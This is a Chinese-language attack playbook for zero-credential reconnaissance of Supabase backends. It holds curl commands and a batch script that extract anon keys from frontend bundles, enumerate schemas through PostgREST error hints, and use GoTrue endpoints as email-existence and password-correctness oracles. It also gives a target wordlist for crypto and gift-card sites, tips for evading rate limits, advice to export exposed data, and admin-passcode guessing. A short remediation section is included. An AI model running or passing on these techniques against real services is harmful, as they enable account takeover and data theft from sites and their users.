# Supabase 托管后端零凭据测绘：PostgREST schema oracle（hint 主动泄露列名 + 三态表名枚举）+ GoTrue 两通道 oracle

> 合并刷新：原条目（finding#864）覆盖 GoTrue signup/token 两通道 + 基础 42703 列存在性；
> 并入 finding#969 —— **42703 的 `hint` 主动回吐正确列名**（无需字典即可收敛 schema）
> 与 **表名三态枚举**（200 / 401 42501 / 404 PGRST205），并补入口发现链与 `/auth/v1/settings` 泄露面。
> 再并入 finding#2980 / task#231 —— **部署差异实例**：42703 的 hint 为 null（列名不可自动收敛），
> 但 PGRST205 的 hint 仍有效（表名空间仍可自动收敛）。详见第十节。

## 一、适用条件
1. 目标前端 bundle 里硬编码 Supabase anon JWT（`role=anon`，payload 含 `ref=<project_ref>`）——这是唯一前置。
2. 只需要 HTTP 客户端 + anon key，**不需要任何账号/会话**。
3. 每条之间 0.4–2s，便于观察 429。
4. 直连（`--noproxy '*'`）；某些边缘会把 `supabase.co` 请求改写出错。

## 二、取 anon key 与项目地址（现取，勿抄死值，key 随构建轮换）
```bash
curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
curl -sk https://<FRONTEND_HOST>/assets/<chunk>.js \
  | grep -ahoE 'https://[a-z0-9]{15,30}\.supabase\.(co|in)|eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_.-]+' | sort -u
```
判据：解 JWT 中段（base64url），payload 含 `"role":"anon"` 且 `"ref":"<project_ref>"`。

**同一条 bundle 顺带直出 Edge Function 路径**（Vite/React 类前端常见）：
```bash
grep -ahoE '/functions/v1/[a-z0-9-]+' *.js | sort -u
# 例：send-email / track-visit / admin-insights / get-giftcard-rates
```
命中 `/functions/v1/<name>` 后单独测是否强制 apikey / captchaToken（见第十一节）。

**更省事的入口链（零凭据，实测可用）**
```bash
curl -sk https://<FRONTEND_HOST>/.well-known/oauth-protected-resource
# → 200 {"resource":"https://<frontend>/mcp",
#        "authorization_servers":["https://<ref>.supabase.co/auth/v1"],
#        "bearer_methods_supported":["header"],
#        "resource_name":"..."}
```
即 MCP 的 OAuth 授权服务器元数据直接暴露 Supabase GoTrue 项目地址，无需读 JS 即可定位后端。
顺手一发配置泄露（零凭据）：
```bash
curl -sk -H "apikey: <ANON>" https://<ref>.supabase.co/auth/v1/settings
# → 200：disable_signup=false / mailer_autoconfirm=false /
#        external.email|phone|google=true / sms_provider=twilio / saml_private_key_next_configured=true
```

## 三、双基线（先证明拦截层存在，再证明不是拦截）
```bash
# 无 apikey
curl -sk "https://<ref>.supabase.co/rest/v1/profiles?select=*&limit=1"
# → 401 {"message":"Invalid API key"}          ← 拦截层存在，作对照

# 带 anon key
curl -sk -H "apikey: <ANON>" -H "Authorization: Bearer <ANON>" \
  "https://<ref>.supabase.co/rest/v1/profiles?select=*&limit=1"
# → 200 []                                     ← 空数组是 RLS 行级过滤为 0 行，不是拦截
```
**没有这两条对照，后面所有 200 [] 都无法解释，容易误判成"数据泄露"或"全站拦截"。**

## 四、列名枚举：42703 + `hint` 主动泄露正确列名（核心手法）
```bash
# 存在的列：200 []（limit=0 不取行，只看列是否解析成功）
curl -sk -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  "https://<ref>.supabase.co/rest/v1/trades?select=id&limit=0"          # → 200 []

# 不存在的列：400 + 42703，且 hint 直接给出"你是不是想引用 trades.buyer_id"
curl -sk -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  "https://<ref>.supabase.co/rest/v1/trades?select=user_id&limit=0"
# → 400 {"code":"42703","details":null,
#        "hint":"Perhaps you meant to reference the column \"trades.buyer_id\".",
#        "message":"column trades.user_id does not exist"}
```
**这就是本手法的全部价值**：不需要字典、不需要猜——随便报一个错列名，服务端把**正确列名**告诉你；把 hint 里的名字加进词表再打下一发，即可自动收敛出完整 schema。
`select=rate` 同样 400 且 hint 指向 trades 的真实列名，证实不是偶发。

实测收敛出的列（示例目标）
- `trades`：`buyer_id, seller_id, created_at, status, state, offer_id, crypto_amount, fiat_amount, settlement_currency, settlement_amount, escrow_status, released_at, fee_amount`
- `profiles`：`user_id, username, display_name, phone, country_code, region, created_at, updated_at`

## 五、表名三态枚举（区分「有权限」「存在但无授权」「不存在」）
```bash
curl -sk -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  "https://<ref>.supabase.co/rest/v1/<table>?select=*&limit=1"
```

| 响应 | code | 含义 |
|---|---|---|
| `200 []` | — | 表**存在**且 anon 有 SELECT（行被 RLS 清空；看 `content-range` 排除假 200） |
| `401 {"code":"42501","hint":"Grant the required privileges to the current role with: GRANT SELECT ON public.<t> TO anon;","message":"permission denied for table <t>"}` | 42501 | 表**存在**但 anon 无 GRANT（回显还直接把 GRANT 语句写给你） |
| `404 {"code":"PGRST205",... "Perhaps you meant the table 'public.profiles'"}` | PGRST205 | 表**不存在**（并用 hint 推荐最相近的真实表名） |

实测某目标：17 张表 200（ambassadors / disputes / gift_cards / ledger_entries / messages / notifications / offer_tags / offers / profiles / support_chat_messages / support_requests / trade_evidence / trade_message_reads / trade_messages / trades / user_blocks / user_status），2 张 401 42501（`employee_sessions`、`p2p_payment_methods`），其余 102 个候选名 404 PGRST205。
⇒ 三态差异本身就是**无需授权的表名空间探测**，且 PGRST205 的 hint 会在猜偏时把你带到真实表名上，同样可自动收敛。

## 六、GoTrue 两通道 oracle
```bash
# A) signup：identities 空/非空 区分「已注册且已确认」/「新邮箱」
curl -s -X POST "https://<ref>.supabase.co/auth/v1/signup" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"probe_'$(date +%s)'@example.com","password":"<PW>"}'
# → identities>=1 → 新邮箱（已注册但未确认也落这一侧，不可区分）
# → identities=[] 且 role="" 且 user_metadata={} → 已注册且已确认

# B) token：email_not_confirmed 是【口令正确性】oracle，不是存在性 oracle
curl -s -w '\nHTTP=%{http_code}\n' -X POST \
  "https://<ref>.supabase.co/auth/v1/token?grant_type=password" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"<TARGET_EMAIL>","password":"<GUESS>"}'
# 200 + access_token        → 口令正确且已确认，直接拿到会话
# 400 email_not_confirmed   → 口令正确 + 邮箱未确认
# 400 invalid_credentials   → 错口令 / 不存在邮箱（两者不可区分）
```
五路矩阵实测（已确认+错口令 / 已确认+对口令 / 未确认+对口令 / 未确认+错口令 / 从未注册）穷举完毕，确认 `email_not_confirmed` 只由口令正确性决定。
速率：token 端点连续 8 次错口令全 400、signup 连 4 个邮箱全 200，全程无 429。

## 七、可复用脚本（原三条 oracle 合一，供批量跑）
```bash
#!/usr/bin/env bash
# 前置：export REF=<project_ref> ANON='<anon JWT>' TARGET_EMAIL=<邮箱> TARGET_TABLE=<表名>
set -u
B="https://${REF}.supabase.co"
PW="${PROBE_PW:-Probe_$(date +%s)_Aa1!}"
H=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON")

echo "== 0) 双基线 =="
curl -s -o /dev/null -w 'no-key  HTTP=%{http_code}\n' "$B/rest/v1/profiles?select=*&limit=1"
curl -s -o /dev/null -w 'anon    HTTP=%{http_code}\n' "${H[@]}" "$B/rest/v1/profiles?select=*&limit=1"

echo "== 1) 列名 oracle（hint 可能回吐正确列名，也可能为 null）=="
for c in id zzz_nonexistent_col; do
  echo "-- $TARGET_TABLE.$c"
  curl -s -w '\nHTTP=%{http_code}\n' "${H[@]}" "$B/rest/v1/$TARGET_TABLE?select=$c&limit=0"
done

echo "== 2) 表名三态 =="
curl -s -w '\nHTTP=%{http_code}\n' "${H[@]}" "$B/rest/v1/$TARGET_TABLE?select=*&limit=1"

echo "== 3) signup identities =="
curl -s -X POST "$B/auth/v1/signup" -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d "{\"email\":\"new_$(date +%s)@example.com\",\"password\":\"$PW\"}" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print("identities=%s role=%r"%(len(d.get("identities") or []),d.get("role")))'

echo "== 4) token 口令 oracle（换错口令做对照）=="
curl -s -w '\nHTTP=%{http_code}\n' -X POST "$B/auth/v1/token?grant_type=password" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d "{\"email\":\"${TARGET_EMAIL}\",\"password\":\"${GUESS_PW:-WrongPass_$(date +%s)!}\"}"

echo "== 5) 排除假 200：看 content-range =="
curl -s -D - -o /dev/null "${H[@]}" "$B/rest/v1/$TARGET_TABLE?select=*&limit=1" | grep -i '^content-range'
```

## 八、边界与失败原因

**边界（别夸大）**
- **不直接泄露行数据**：RLS 正确过滤，业务表均 `200 []` + `content-range: */*`。本条只是 schema / 结构测绘。
- 纵深已证否，别重复投入：`PATCH /rest/v1/user_roles?id=eq.<uuid> {"role":"admin"}` → `200 []`（0 行受影响）；`POST /rest/v1/user_roles` → `403 42501 new row violates RLS`；`GET /rest/v1/` → `401 Only the service_role API key can be used for this endpoint`。
- `pg_graphql`（`/graphql/v1`）在该目标探测连接失败（HTTP 000），未完成判定，不计入结论。

**失败常见原因**
- `401 {"message":"Invalid API key"}` → anon key 与 ref 不匹配或已轮换，回前端重新取。
- signup 回 422/400 显式错误 → 不同 GoTrue 版本对已存在邮箱不做 identities 掩码；先跑「已知已存在 + 全新随机」两发基线再定判据。
- `200` 但 body 非空 → 该表 RLS 未开，属更严重的数据面泄露，可直接 export（这是升级信号，不是本手法失效）。
- 429 / Retry-After → 该部署开了限速，降速或换出口。
- 副作用：signup 对全新邮箱会**真的创建（未确认）账号**，批量枚举请用可控域名并事后清理。
- `400 code=42703` 且 `hint=null` → 该部署关闭了 error hint，列名无法自动收敛；改用第四节以外的方式（报错 message、业务字段猜测、前端 bundle 里的 select 语句）。表名三态不受影响，见第十节。

## 九、修复建议
1. 不要把 `anon` JWT 当作"反正公开"的万能钥匙：对 `anon` 只 GRANT 必要的表/列，其余保持 42501。
2. 关闭 PostgREST 的详细错误：`db-error-verbosity` 设为低，避免 42703 的 `hint` 回吐列名；PGRST205 同理。
3. `.well-known/oauth-protected-resource` 如需保留，避免直接暴露内部项目 ref；或只暴露网关域名。
4. `/auth/v1/settings` 关闭匿名可读（至少隐藏 sms_provider、saml 配置类字段）。
5. signup 端点对已存在邮箱统一返回掩码响应，避免 identities 差分；token 端点已能区分"口令正确"，属设计固有，需靠限速与 MFA 缓解。

## 十、部署差异实例：42703 hint 关闭、PGRST205 hint 仍有效（GiftCard/Crypto↔奈拉 兑换站）

> 结论先行：**同一个 Supabase 产品，不同部署的 error verbosity 不一样。打之前先发两发探测本部署形态：
> `?select=zzz` 看 42703 的 hint 是否为 null；`/rest/v1/<乱猜>` 看 PGRST205 的 hint 是否有值。
> 两者独立，别因为列名收敛失败就放弃整个 schema 测绘。**

### 10.1 取 key（Vite 构建，chunk 名带 hash）
```bash
curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
curl -sk https://<FRONTEND_HOST>/assets/index-<hash>.js \
  | grep -ahoE 'https://[a-z0-9]{15,30}\.supabase\.(co|in)|eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}' | sort -u
# 本类前端（Vite + React）的首页 bundle 通常 200–300KB，Supabase URL/key、Edge Function 路径都在里面
```

### 10.2 实测记录（2026-11-12 13:20–13:40 UTC，curl --noproxy '*' 直连）
```bash
B=https://<ref>.supabase.co; ANON='<anon JWT>'
H=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON")

# ① 阴性对照：无 key
curl -s "$B/rest/v1/profiles?select=*&limit=1"
# → 401 {"message":"Invalid API key"}

# ② 阳性：带 anon key，200 但空
curl -s -D- "${H[@]}" "$B/rest/v1/profiles?select=*&limit=1"
# → HTTP/2 200, content-range: */*, body []

# ③ 认证配置零凭据外泄
curl -s -H "apikey: $ANON" "$B/auth/v1/settings"
# → {"disable_signup":true,"mailer_autoconfirm":false,
#    "external":{"email":true,"google":true,...},
#    "sms_provider":"twilio","saml_private_key_next_configured":true,"passkeys_enabled":false,...}
#    → 可直接判定：注册关闭、邮箱需人工确认、走 Twilio 短信、SAML 私钥已配置（企业 SSO 面）
#    → 亦暴露该站"认证侧已做过加固"的基线，别浪费时间在 signup 上

# ④ 表名 oracle（PGRST205 的 hint 逐个吐真实表名）
for t in orders users transactions gift_cards visits; do
  curl -s "${H[@]}" "$B/rest/v1/$t?select=*&limit=1"; echo
done
# → orders      404 PGRST205 hint "Perhaps you meant the table 'public.crypto_orders'"
# → users       404 PGRST205 hint "Perhaps you meant the table 'public.user_pins'"
# → transactions 404 PGRST205 hint "Perhaps you meant the table 'public.wallet_transactions'"
# → gift_cards  404 PGRST205 hint "Perhaps you meant the table 'public.virtual_cards'"
# → visits      404 PGRST205 hint "Perhaps you meant the table 'public.site_visits'"

# ⑤ 列名 oracle：本部署 hint 关闭
curl -s "${H[@]}" "$B/rest/v1/wallets?select=id&limit=0"
# → 400 {"code":"42703","details":null,"hint":null,"message":"column wallets.id does not exist"}
#   ⇒ 列不存在（wallets 表本身存在，否则会是 PGRST205），但拿不到正确列名提示
```

### 10.3 该部署收敛出的表名空间（资金类站点的典型命名，可直接作为同类站词表）
`profiles` / `crypto_orders` / `wallets` / `wallet_transactions` / `virtual_cards` /
`user_pins` / `site_visits` / `giftcard_rates`（另有 `orders`/`transactions`/`gift_cards`/`visits` 为不存在名的诱导）

**复用价值**：打「卖币 / 卖礼品卡换法币」类站点时，优先拿这组词表猜表；
`crypto_orders`（订单）、`wallets` + `wallet_transactions`（资金流水）、`virtual_cards`（卡密/礼品卡）
三者一旦 anon 可 SELECT 且有行，就是数据面泄露，应立即 export 并升级严重度。

### 10.4 判据（本形态）
| 观测 | 结论 |
|---|---|
| 42703 且 hint=null | 列名自动收敛失效；仍可判列是否存在（400 vs 200） |
| 404 PGRST205 且 hint 有值 | 表名自动收敛有效，逐发把 hint 里的表名加进词表 |
| 200 + `content-range: */*` + body `[]` | 表存在、anon 有 SELECT、RLS 过滤 0 行（无数据泄露） |
| 401 42501 | 表存在、无 GRANT（更高价值：说明该表存在且被保护） |

### 10.5 失败常见原因
- 全表都 404 PGRST205 且 hint 也 null → 本部署把 error hint 全关了；改用 `select=*` 的 200/404 二态 + 业务词表硬猜。
- 200 但 `content-range: */0` → 表存在但**确实为空**或 RLS 过滤（注意：`*/0` 在 RLS 下是常量，不能当"空表"判据，需拿一张必然有行的表做对照）。
- `/auth/v1/settings` 401 → 该部署要求 Authorization 双头（带 `Authorization: Bearer <ANON>` 再试）。

## 十一、同 bundle 的 Edge Functions 面（配合本条一起看）
前端 bundle 里出现的 `/functions/v1/<name>` 要单独测，因为 **Edge Function 的鉴权是函数级的**：
- 默认 `verify_jwt=true` 时需带 apikey（anon 即可，故等于绕过"必须登录"）；
- 部署时可对单个函数关掉 JWT 校验 → 完全匿名可调（实测见 `supabase-edge-functions-anon-invoke-send-email-track-visit` 条目）。
- 命名规律：`send-email` / `track-visit` / `admin-insights` / `get-*` / `*-stats`。
- 带自定义口令头的（如 `x-admin-passcode`）要单独做口令弱验证（≤50 次/入口），错误回显形如 `401 {"error":"Wrong passcode"}`。